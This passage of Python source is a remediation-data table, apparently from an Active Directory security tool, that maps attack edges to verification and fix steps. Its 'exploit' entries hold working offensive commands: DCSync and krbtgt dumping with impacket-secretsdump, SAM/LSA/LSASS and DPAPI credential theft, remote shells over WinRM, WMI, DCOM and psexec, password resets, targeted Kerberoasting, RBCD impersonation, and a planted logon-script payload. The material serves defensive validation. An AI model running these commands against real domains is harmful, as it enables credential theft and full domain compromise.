                    "groups to see who is effectively an admin."
                ),
                "command": (
                    "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { "
                    "Get-LocalGroupMember -Group 'Administrators' }"
                ),
                "methods": ["remove_local_admin_grant"],
                "fixed_when": (
                    "The cross-tier principal is no longer in the host's local Administrators "
                    "group."
                ),
            },
            {
                "platform": "windows",
                "audience": "sysadmin",
                "intro": "Trace a domain group that is nested into local Administrators via GPO.",
                "command": "Get-ADGroupMember -Identity '{source_group}' -Recursive |\n  Select-Object name, objectClass",
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Confirm the admin relationship without dumping anything: the 'Pwn3d!' marker "
                    "is printed only when the account is a local administrator."
                ),
                "command": "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
                "methods": ["remove_local_admin_grant"],
                "fixed_when": "The principal no longer has local administrator access on the host.",
            },
        ],
        "exploit": [
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Prove local admin by executing a command over WMI, the quieter transport (it "
                    "logs Event 4688)."
                ),
                "command": "impacket-wmiexec -k -no-pass {domain}/<user>@{target_hostname}",
                "methods": ["remove_local_admin_grant"],
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "The same proof through an SCM service, which runs as SYSTEM and is louder "
                    "(it logs Event 7045)."
                ),
                "command": "impacket-psexec {domain}/<user>:<password>@{target_hostname}",
                "methods": ["remove_local_admin_grant"],
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Confirm admin + harvest secrets from a low-noise probe. A 'Pwn3d!' marker == "
                    "local admin."
                ),
                "command": "nxc smb {target_hostname} -u <user> -p <password> -d {domain}\nnxc smb {target_hostname} -u <user> -p <password> -d {domain} --sam --lsa",
                "methods": ["remove_local_admin_grant"],
                "fixed_when": (
                    "The principal can no longer authenticate as a local administrator on the "
                    "host."
                ),
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Reducing local Administrators leaves local admin access intact if the "
                    "cross-tier principal stays in the group. Verify whether it still "
                    "authenticates as an administrator."
                ),
                "command": "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
                "methods": ["reduce_local_administrators_on_host"],
            },
        ],
        "gaps": [
            {
                "method": "reduce_local_administrators_on_host",
                "kind": "verify",
                "reason": (
                    "No single read confirms the reduced local Administrators membership. Review "
                    "the full group against the approved list and confirm the cross-tier "
                    "principal was removed."
                ),
            },
        ],
        "references": [
            {
                "title": "The Hacker Recipes: Lateral Movement",
                "url": "https://www.thehacker.recipes/ad/movement/lateral-movement",
            },
        ],
    },
    "canrdp": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List who may log on via RDP: the local Remote Desktop Users group plus anyone "
                        "in local Administrators."
                    ),
                    (
                        "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { "
                        "Get-LocalGroupMember -Group 'Remote Desktop Users' }"
                    ),
                ),
                "remove_remote_desktop_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.windows.rdp_group.fixed_when"),
            ),
            _vw(
                "Confirm the RDP service is enabled and check whether NLA is required.",
                (
                    "Get-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server' "
                    "-Name fDenyTSConnections"
                ),
            ),
            _for_methods(
                _vl(
                    (
                        "Non-destructive check that the account is permitted an interactive RDP logon "
                        "(no session opened)"
                    ),
                    "nxc rdp {target_hostname} -u <user> -p <password> -d {domain}",
                ),
                "remove_remote_desktop_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.linux.rdp_denied.fixed_when"),
            ),
        ),
        "gaps": (
            {
                "method": "limit_remote_desktop_users_on_host",
                "kind": "verify",
                "reason": writer_pending("cross_tier_remote_session.gap.verify.limit_remote_desktop_users_on_host.reason"),
            },
            {
                "method": "limit_remote_desktop_users_on_host",
                "kind": "exploit",
                "reason": writer_pending("cross_tier_remote_session.gap.exploit.limit_remote_desktop_users_on_host.reason"),
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    (
                        "Confirm RDP is reachable and the account can log on interactively. 'Pwn3d!' "
                        "== interactive logon allowed."
                    ),
                    "nxc rdp {target_hostname} -u <user> -p <password> -d {domain}",
                ),
                "remove_remote_desktop_grant",
                fixed_when=writer_pending("cross_tier_remote_session.exploit.linux.rdp_logon.fixed_when"),
            ),
            _for_methods(
                _xl(
                    "Open the session from a Linux vantage.",
                    "xfreerdp /v:{target_hostname} /u:<user> /p:<password> /d:{domain} /cert:ignore",
                ),
                "remove_remote_desktop_grant",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Lateral Movement",
                "url": "https://www.thehacker.recipes/ad/movement/lateral-movement",
            },
        ),
    },
    "canpsremote": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List who may connect over WinRM: the local Remote Management Users group plus "
                        "local Administrators."
                    ),
                    (
                        "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { "
                        "Get-LocalGroupMember -Group 'Remote Management Users' }"
                    ),
                ),
                "remove_remote_management_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.windows.winrm_group.fixed_when"),
            ),
            _vw(
                "Confirm the WinRM service is listening and inspect the endpoint ACL.",
                (
                    "Test-WSMan -ComputerName {target_hostname}\n"
                    "Get-PSSessionConfiguration -Name Microsoft.PowerShell | Select-Object "
                    "-ExpandProperty Permission"
                ),
            ),
            _for_methods(
                _vl(
                    (
                        "Non-destructive check that the account is permitted a WinRM session (no "
                        "command run)"
                    ),
                    "nxc winrm {target_hostname} -u <user> -p <password> -d {domain}",
                ),
                "remove_remote_management_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.linux.winrm_denied.fixed_when"),
            ),
        ),
        "gaps": (
            {
                "method": "limit_remote_management_users_on_host",
                "kind": "verify",
                "reason": writer_pending("cross_tier_remote_session.gap.verify.limit_remote_management_users_on_host.reason"),
            },
            {
                "method": "limit_remote_management_users_on_host",
                "kind": "exploit",
                "reason": writer_pending("cross_tier_remote_session.gap.exploit.limit_remote_management_users_on_host.reason"),
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Confirm WinRM access and command execution. 'Pwn3d!' == remote exec allowed.",
                    (
                        "nxc winrm {target_hostname} -u <user> -p <password> -d {domain}\n"
                        "nxc winrm {target_hostname} -u <user> -p <password> -d {domain} -x 'whoami "
                        "/all'"
                    ),
                ),
                "remove_remote_management_grant",
                fixed_when=writer_pending("cross_tier_remote_session.exploit.linux.winrm_exec.fixed_when"),
            ),
            _for_methods(
                _xl(
                    "Open an interactive remote shell instead.",
                    "evil-winrm -i {target_hostname} -u <user> -p <password>",
                ),
                "remove_remote_management_grant",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Lateral Movement",
                "url": "https://www.thehacker.recipes/ad/movement/lateral-movement",
            },
        ),
    },
    "executedcom": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "Confirm the account is a local admin (the prerequisite) and inspect the DCOM "
                        "launch/activation ACL on the target."
                    ),
                    (
                        "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { "
                        "Get-LocalGroupMember -Group 'Administrators' }"
                    ),
                ),
                "remove_distributed_com_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.windows.dcom_group.fixed_when"),
            ),
            _vw(
                (
                    "Review DCOM defaults and per-AppID permissions with the DCOM Config UI. "
                    "Component Services > Computers > My Computer > COM Security."
                ),
                "dcomcnfg",
            ),
            _for_methods(
                _vl(
                    (
                        "Confirm remote code-execution reach over the target (admin marker), "
                        "read-only. 'Pwn3d!' == exec-capable."
                    ),
                    "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
                ),
                "remove_distributed_com_grant",
                fixed_when=writer_pending("cross_tier_remote_session.verify.linux.dcom_denied.fixed_when"),
            ),
        ),
        "gaps": (
            {
                "method": "limit_distributed_com_users_on_host",
                "kind": "verify",
                "reason": writer_pending("cross_tier_remote_session.gap.verify.limit_distributed_com_users_on_host.reason"),
            },
            {
                "method": "limit_distributed_com_users_on_host",
                "kind": "exploit",
                "reason": writer_pending("cross_tier_remote_session.gap.exploit.limit_distributed_com_users_on_host.reason"),
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Execute a command through a DCOM object on the target (admin required)",
                    (
                        "impacket-dcomexec -object MMC20 {domain}/<user>:<password>@{target_hostname} "
                        "'whoami'"
                    ),
                ),
                "remove_distributed_com_grant",
                fixed_when=writer_pending("cross_tier_remote_session.exploit.linux.dcom_exec.fixed_when"),
            ),
            _for_methods(
                _xl(
                    "The same execution through the ShellWindows object, authenticating with Kerberos.",
                    (
                        "impacket-dcomexec -object ShellWindows -k -no-pass "
                        "{domain}/<user>@{target_hostname} 'whoami'"
                    ),
                ),
                "remove_distributed_com_grant",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: DCOM",
                "url": "https://www.thehacker.recipes/ad/movement/dcom",
            },
        ),
    },
    "hassession": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List the interactive sessions on the host to confirm a higher-tier account is "
                        "logged on."
                    ),
                    "Invoke-Command -ComputerName {source_hostname} -ScriptBlock { query user }",
                ),
                "block_privileged_logons_to_host",
                fixed_when="No higher-tier account has an interactive session on the host.",
            ),
            _vw(
                "Alternatively, enumerate the logon sessions and their principals.",
                (
                    "Get-CimInstance -ClassName Win32_LoggedOnUser -ComputerName {source_hostname} "
                    "|\n"
                    "  Select-Object Antecedent"
                ),
            ),
            _for_methods(
                _vl(
                    "Read-only enumeration of who is currently logged on to the host.",
                    "nxc smb {source_hostname} -u <user> -p <password> -d {domain} --loggedon-users",
                ),
                "block_privileged_logons_to_host",
                fixed_when="No higher-tier account is logged on to the host.",
            ),
        ),
        "gaps": (
            {
                "method": "use_dedicated_tier_accounts_jump",
                "kind": "verify",
                "reason": "No single session read confirms dedicated tier accounts and jump hosts. Check the tier model and logon-restriction policy to confirm higher-tier accounts no longer log on here.",
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Enumerate active sessions to find which privileged user is logged on.",
                    "nxc smb {source_hostname} -u <user> -p <password> -d {domain} --loggedon-users",
                ),
                "block_privileged_logons_to_host",
            ),
            _for_methods(
                _xl(
                    (
                        "With admin on the host, register a task under that user's session to "
                        "impersonate them (Task Scheduler RPC over SMB)"
                    ),
                    "impacket-atexec -k -no-pass {domain}/<user>@{source_hostname} 'whoami'",
                ),
                "block_privileged_logons_to_host",
                fixed_when="No higher-tier session exists on the host to steal or impersonate.",
            ),
            _for_methods(
                _xl(
                    "Until logon restrictions are enforced, dedicated tier accounts and jump hosts still allow higher-tier sessions to land here and be stolen. Check whether one is present.",
                    "nxc smb {source_hostname} -u <user> -p <password> -d {domain} --loggedon-users",
                ),
                "use_dedicated_tier_accounts_jump",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Impersonation",
                "url": "https://www.thehacker.recipes/ad/movement/impersonation",
            },
        ),
    },
    "scheduledtask": {
        "verify": (
            _vw(
                (
                    "Inspect scheduled tasks on the host and the principal each runs as: a task "
                    "bound to a user session that no admin created is suspicious."
                ),
                (
                    "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { "
                    "Get-ScheduledTask | Select-Object TaskName, "
                    "@{n='RunAs';e={$_.Principal.UserId}} }"
                ),
            ),
            _vw(
                "Confirm who is logged on (the impersonation target)",
                "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { query user }",
            ),
            _vl(
                (
                    "Read-only enumeration of logged-on users (the impersonation targets) on the "
                    "host."
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain} --loggedon-users",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Register + run a task under the target host (Task Scheduler RPC over SMB) "
                    "(or, to impersonate a specific logged-on user's session, schtasks the task "
                    "with that session's principal once admin is established)"
                ),
                "impacket-atexec -k -no-pass {domain}/<user>@{target_hostname} 'whoami'",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Impersonation",
                "url": "https://www.thehacker.recipes/ad/movement/impersonation",
            },
        ),
    },
    "getchanges": {
        "verify": (
            _vw(
                (
                    "Read the domain head's ACL and list every principal granted the Get-Changes "
                    "replication right: only DCs/DA/EA should appear. (GUID 1131f6aa-... = "
                    "DS-Replication-Get-Changes)"
                ),
                (
                    "(Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access |\n"
                    "  Where-Object { $_.ObjectType -eq '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2' } |\n"
                    "  Select-Object IdentityReference, ActiveDirectoryRights"
                ),
            ),
            _vl(
                (
                    "Enumerate who holds the replication rights over the domain object (read-only "
                    "ACL analysis)"
                ),
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{domain_dn} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "With the replication rights, replicate a specific account's secrets.",
                (
                    "impacket-secretsdump -k -no-pass -just-dc-user <target-account> "
                    "{domain}/<user>@<dc_fqdn>"
                ),
            ),
            _xl(
                "Replicate the whole directory instead of one account.",
                "impacket-secretsdump -just-dc {domain}/<user>:<password>@{dc_ip}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dcsync",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync",
            },
        ),
    },
    "getchangesall": {
        "verify": (
            _vw(
                (
                    "List principals granted the Get-Changes-All replication right on the domain "
                    "head: only DCs/DA/EA should appear. (GUID 1131f6ad-... = "
                    "DS-Replication-Get-Changes-All)"
                ),
                (
                    "(Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access |\n"
                    "  Where-Object { $_.ObjectType -eq '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } |\n"
                    "  Select-Object IdentityReference, ActiveDirectoryRights"
                ),
            ),
            _vl(
                (
                    "Enumerate who holds the Get-Changes-All right over the domain object "
                    "(read-only ACL analysis)"
                ),
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{domain_dn} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Full DCSync of the directory (both rights present)",
                "impacket-secretsdump -just-dc {domain}/<user>:<password>@{dc_ip}",
            ),
            _xl(
                "(target only krbtgt for a Golden Ticket key)",
                (
                    "impacket-secretsdump -k -no-pass -just-dc-user krbtgt "
                    "{domain}/<user>@<dc_fqdn>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dcsync",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync",
            },
        ),
    },
    "getchangesinfilteredset": {
        "verify": (
            _vw(
                (
                    "List who holds the Get-Changes-In-Filtered-Set right on the domain head: only "
                    "Domain Controllers should. (GUID 89e95b76-... = "
                    "DS-Replication-Get-Changes-In-Filtered-Set)"
                ),
                (
                    "(Get-Acl \"AD:$((Get-ADDomain).DistinguishedName)\").Access |\n"
                    "  Where-Object { $_.ObjectType -eq '89e95b76-444d-4c62-991a-0facbeda640c' } |\n"
                    "  Select-Object IdentityReference, ActiveDirectoryRights"
                ),
            ),
            _vl(
                (
                    "Read-only ACL analysis of who holds the filtered-set replication right over "
                    "the domain object."
                ),
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{domain_dn} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "With all replication rights, a directory dump can also return the "
                    "filtered-set attributes (e.g. LAPS) alongside account hashes. (LAPS password "
                    "attribute is exposed to the same replication reach)"
                ),
                "impacket-secretsdump -just-dc {domain}/<user>:<password>@{dc_ip}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dcsync",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync",
            },
        ),
    },
    "dumplsa": {
        "verify": (
            _vw(
                (
                    "Confirm the account is a local admin (the prerequisite) and inspect which "
                    "services run as a domain account (whose passwords are stored as LSA secrets)"
                ),
                (
                    "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-CimInstance "
                    "Win32_Service | Where-Object { $_.StartName -like '*\\\\*' } |\n"
                    "  Select-Object Name, StartName }"
                ),
            ),
            _vl(
                (
                    "Confirm admin reach over the host (read-only marker, no dump) 'Pwn3d!' == "
                    "LSA-dump-capable."
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
            ),
        ),
        "exploit": (
            _xl(
                "Read LSA secrets remotely (recovers service-account + machine-account keys)",
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain} --lsa",
            ),
            _xl(
                "The same remote read, authenticating with Kerberos only.",
                "impacket-secretsdump -k -no-pass {domain}/<user>@<target-fqdn>",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: SAM And LSA Secrets",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/sam-and-lsa-secrets",
            },
        ),
    },
    "dumpsam": {
        "verify": (
            _vw(
                (
                    "Confirm the account is a local admin (the prerequisite) and check whether the "
                    "host's local administrator password is managed and unique."
                ),
                (
                    "Get-LapsADPassword -Identity {target_identity} -AsPlainText\n"
                    "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-LocalUser |\n"
                    "  Select-Object Name, Enabled, PasswordLastSet }"
                ),
            ),
            _vl(
                (
                    "Confirm admin reach over the host (read-only marker, no dump) 'Pwn3d!' == "
                    "SAM-dump-capable."
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
            ),
        ),
        "exploit": (
            _xl(
                "Read the SAM + SYSTEM hives remotely and parse local hashes.",
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain} --sam",
            ),
            _xl(
                "The same remote read, authenticating with Kerberos only.",
                "impacket-secretsdump -k -no-pass {domain}/<user>@<target-fqdn>",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: SAM And LSA Secrets",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/sam-and-lsa-secrets",
            },
        ),
    },
    "dumplsass": {
        "verify": (
            _vw(
                (
                    "Confirm the account is a local admin (the prerequisite) and check whether "
                    "LSASS is protected (RunAsPPL) and Credential Guard is enabled: both harden "
                    "this path."
                ),
                (
                    "Get-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Lsa' -Name RunAsPPL "
                    "-ErrorAction SilentlyContinue\n"
                    "Get-CimInstance -ClassName Win32_DeviceGuard -Namespace "
                    "root\\Microsoft\\Windows\\DeviceGuard"
                ),
            ),
            _vl(
                (
                    "Confirm admin reach over the host (read-only marker, no dump) 'Pwn3d!' == "
                    "LSASS-dump-capable."
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Dump LSASS and parse credentials remotely (SYSTEM required) (or, obtain a "
                    "dump and parse offline with an LSASS parser)"
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain} -M lsassy",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Lsass",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/lsass",
            },
        ),
    },
    "dumpdpapi": {
        "verify": (
            _vw(
                (
                    "Confirm the account is a local admin (the prerequisite) and locate the DPAPI "
                    "master keys and credential blobs in a user profile. The domain DPAPI backup "
                    "key lives on the DC and is DA-protected."
                ),
                (
                    "Invoke-Command -ComputerName {target_hostname} -ScriptBlock { Get-ChildItem "
                    "\"$env:APPDATA\\Microsoft\\Protect\" -Recurse -Force }"
                ),
            ),
            _vl(
                (
                    "Confirm admin reach over the host holding the profile (read-only marker, no "
                    "decryption) 'Pwn3d!' == DPAPI-reachable."
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -d {domain}",
            ),
        ),
        "exploit": (
            _xl(
                "Recover the domain DPAPI backup key (needs DA-level rights on the DC)",
                "impacket-dpapi backupkeys -t {domain}/<user>:<password>@{dc_ip} --export",
            ),
            _xl(
                "Decrypt a user's master key, then a credential/vault blob.",
                (
                    "impacket-dpapi masterkey -file <masterkey_file> -pvk <backupkey.pvk>\n"
                    "impacket-dpapi credential -file <credential_blob> -key <decrypted_masterkey>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dpapi",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/dpapi",
            },
        ),
    },
    "synclapspassword": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List which principals can READ the LAPS password attribute on the computer "
                        "object: only sanctioned admins should."
                    ),
                    (
                        "(Get-Acl \"AD:$((Get-ADComputer {target_identity}).DistinguishedName)\").Access "
                        "|\n"
                        "  Where-Object { $_.ActiveDirectoryRights -match 'ReadProperty' } |\n"
                        "  Select-Object IdentityReference, ActiveDirectoryRights, ObjectType"
                    ),
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.verify.windows.sync_read_acl.fixed_when"),
            ),
            _for_methods(
                _vw(
                    "Confirm the attribute is populated on the computer object.",
                    "Get-ADComputer {target_identity} -Properties ms-Mcs-AdmPwd, msLAPS-Password",
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.verify.windows.sync_attr.fixed_when"),
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only enumeration of who can read the LAPS attribute (no password "
                        "retrieved)"
                    ),
                    "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --module laps",
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.verify.linux.sync_laps.fixed_when"),
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Read the LAPS local-admin password from the computer object (legacy LAPS)",
                    "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --module laps",
                ),
                "restrict_laps_read",
            ),
            _for_methods(
                _xl(
                    "The same read as a direct query of the ms-Mcs-AdmPwd attribute.",
                    (
                        "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                        "{target_identity} --attr ms-Mcs-AdmPwd"
                    ),
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.exploit.linux.sync_read.fixed_when"),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Read LAPS Password",
                "url": "https://www.thehacker.recipes/ad/movement/dacl/read-laps-password",
            },
        ),
    },
    "kerberoskeylist": {
        "verify": (
            _vw(
                (
                    "Inspect the RODC's password-replication policy: which accounts' secrets the "
                    "RODC is allowed to cache is what bounds this attack."
                ),
                "Get-ADDomainControllerPasswordReplicationPolicy -Identity <RODC> -Allowed",
            ),
            _vw(
                "Confirm the per-RODC krbtgt account and its key material.",
                "Get-ADUser -Filter 'name -like \"krbtgt_*\"' -Properties msDS-KrbTgtLinkBl",
            ),
            _vl(
                "Read-only enumeration of the RODC krbtgt accounts (no ticket forged)",
                (
                    "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --query "
                    "'(name=krbtgt_*)' 'name'"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "With a forged RODC golden ticket in the ccache, request the Key List data (NT "
                    "hash) for a target account from a writable DC. (the RODC-scoped ticket must "
                    "already be present, e.g. KRB5CCNAME set)"
                ),
                "impacket-getST -k -no-pass -key-list {domain}/{target_identity}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Kerberos Key List Attack",
                "url": "https://www.thehacker.recipes/ad/movement/kerberos/kerberos-key-list-attack",
            },
        ),
    },
    "owns": {
        "verify": (
            _vw(
                (
                    "Read the owner of the object's security descriptor: an unexpected owner is "
                    "the finding."
                ),
                (
                    "{target_dn_resolution}\n"
                    "(Get-Acl \"AD:$dn\").Owner"
                ),
            ),
            _vw(
                "Read the same owner from the object's nTSecurityDescriptor attribute.",
                (
                    "Get-ADObject -Identity $dn -Properties nTSecurityDescriptor |\n"
                    "  ForEach-Object { $_.nTSecurityDescriptor.Owner }"
                ),
            ),
            _vl(
                "Read-only lookup of the object's owner via its security descriptor.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{target_identity} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Grant yourself full control over the object you own, then abuse it.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> add genericAll "
                    "{target_identity} <user>"
                ),
            ),
            _xl(
                "The same grant with the ACE editor.",
                (
                    "dacledit.py -action write -rights FullControl -principal <user> -target "
                    "{target_identity} {domain}/<user>:<password>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dacl",
                "url": "https://www.thehacker.recipes/ad/movement/dacl",
            },
        ),
    },
    "allextendedrights": {
        "verify": (
            _vw(
                (
                    "List the ACEs that grant All-Extended-Rights (ObjectType all-zeros GUID with "
                    "the ExtendedRight bit) over the object."
                ),
                (
                    "{target_dn_resolution}\n"
                    "(Get-Acl \"AD:$dn\").Access |\n"
                    "  Where-Object { $_.ActiveDirectoryRights -match 'ExtendedRight' -and "
                    "$_.ObjectType -eq '00000000-0000-0000-0000-000000000000' } |\n"
                    "  Select-Object IdentityReference, ActiveDirectoryRights"
                ),
            ),
            _vl(
                "Read-only ACL analysis of who holds extended rights over the object.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{target_identity} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Target USER. Reset the password using the extended right.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> set password "
                    "{target_identity} 'Newp@ss123!'"
                ),
            ),
            _xl(
                "Target COMPUTER. Read its LAPS local-admin password.",
                "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --module laps",
            ),
            _xl(
                "Target DOMAIN object. The set includes the replication rights (DCSync)",
                "impacket-secretsdump -just-dc {domain}/<user>:<password>@{dc_ip}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dacl",
                "url": "https://www.thehacker.recipes/ad/movement/dacl",
            },
        ),
    },
    "writespn": {
        "verify": (
            _vw(
                (
                    "List which principals can WRITE the servicePrincipalName property of the "
                    "target account."
                ),
                (
                    "(Get-Acl \"AD:$((Get-ADUser {target_identity}).DistinguishedName)\").Access |\n"
                    "  Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty' -and\n"
                    "    ($_.ObjectType -eq 'f3a64788-5306-11d1-a9c5-0000f80367c1' -or\n"
                    "     $_.ObjectType -eq '00000000-0000-0000-0000-000000000000') } |\n"
                    "  Select-Object IdentityReference, ActiveDirectoryRights"
                ),
            ),
            _vl(
                "Read-only ACL analysis of who can write the SPN of the target account.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{target_identity} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Add an SPN to the target, then roast it, then clean up.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> set object "
                    "{target_identity} servicePrincipalName -v 'fake/svc'\n"
                    "impacket-GetUserSPNs {domain}/<user>:<password> -dc-ip {dc_ip} -request-user "
                    "{target_identity} -outputfile roast.txt\n"
                    "hashcat -m 13100 roast.txt wordlist.txt\n"
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> set object "
                    "{target_identity} servicePrincipalName -v ''"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Targeted Kerberoasting",
                "url": "https://www.thehacker.recipes/ad/movement/dacl/targeted-kerberoasting",
            },
        ),
    },
    "writeaccountrestrictions": {
        "verify": (
            _vw(
                (
                    "List who can write the account-restrictions property set on the computer "
                    "object, and read the current RBCD attribute."
                ),
                (
                    "(Get-Acl \"AD:$((Get-ADComputer {target_identity}).DistinguishedName)\").Access "
                    "|\n"
                    "  Where-Object { $_.ObjectType -eq '4c164200-20c0-11d0-a768-00aa006e0529' }\n"
                    "Get-ADComputer {target_identity} -Properties "
                    "msDS-AllowedToActOnBehalfOfOtherIdentity"
                ),
            ),
            _vl(
                "Read-only ACL analysis of who can write account restrictions on the computer.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{target_identity} --attr nTSecurityDescriptor"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Point the target computer's RBCD attribute at a controlled account, then "
                    "impersonate a privileged user to a service on the target."
                ),
                (
                    "impacket-rbcd -delegate-from '<new_computer>$' -delegate-to '{target_identity}' "
                    "-action write {domain}/<user>:<password>\n"
                    "impacket-getST -spn cifs/{target_hostname} -impersonate Administrator -dc-ip "
                    "{dc_ip} {domain}/'<new_computer>$':<machine_pass>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: RBCD",
                "url": "https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd",
            },
        ),
    },
    "writelogonscript": {
        "verify": (
            _vw(
                (
                    "Read the target's current logon script and list who can WRITE the scriptPath "
                    "attribute."
                ),
                (
                    "Get-ADUser {target_identity} -Properties scriptPath | Select-Object "
                    "SamAccountName, scriptPath\n"
                    "(Get-Acl \"AD:$((Get-ADUser {target_identity}).DistinguishedName)\").Access |\n"
                    "  Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty' } |\n"
                    "  Select-Object IdentityReference, ObjectType"
                ),
            ),
            _vl(
                "Read-only lookup of the target's logon script and object ACL.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> get object "
                    "{target_identity} --attr scriptPath"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Set the target's logon script to a payload the workstation will run. (place "
                    "evil.bat on \\\\{domain}\\NETLOGON, then wait for {target} to log on)"
                ),
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> set object "
                    "{target_identity} scriptPath -v 'evil.bat'"
                ),
            ),
        ),
        "references": (
            {
